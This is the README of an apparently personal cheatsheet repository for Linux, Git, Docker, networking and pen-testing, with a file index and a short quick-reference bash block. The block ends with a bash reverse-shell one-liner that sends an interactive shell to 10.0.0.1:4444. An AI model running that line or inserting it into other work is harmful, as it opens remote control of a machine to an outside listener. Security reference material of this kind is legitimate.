# dev-cheatsheets

A personal reference for Linux, Git, Docker, networking, and pen-testing.
Organized for quick lookup — not a tutorial, just the commands you actually reach for.

---

## Index

| File | Contents |
|------|----------|
| [linux.md](linux.md) | File system, permissions, processes, I/O redirection |
| [git.md](git.md) | Everyday Git, branching, history rewriting, recovery |
| [docker.md](docker.md) | Images, containers, volumes, compose |
| [networking.md](networking.md) | Interfaces, routing, SSH, traffic inspection |
| [pentest.md](pentest.md) | Recon, scanning, exploitation tools, shells |

---

## Quick Reference

```bash
# find a file anywhere
find / -name "target.txt" 2>/dev/null

# check who's listening
ss -tlnp

# quickly serve a directory over HTTP
python3 -m http.server 8080

# base64 decode inline
echo "dGVzdA==" | base64 -d

# one-liner reverse shell (bash)
bash -i >& /dev/tcp/10.0.0.1/4444 0>&1
```

---

> Made for personal use. Contributions welcome via PR.
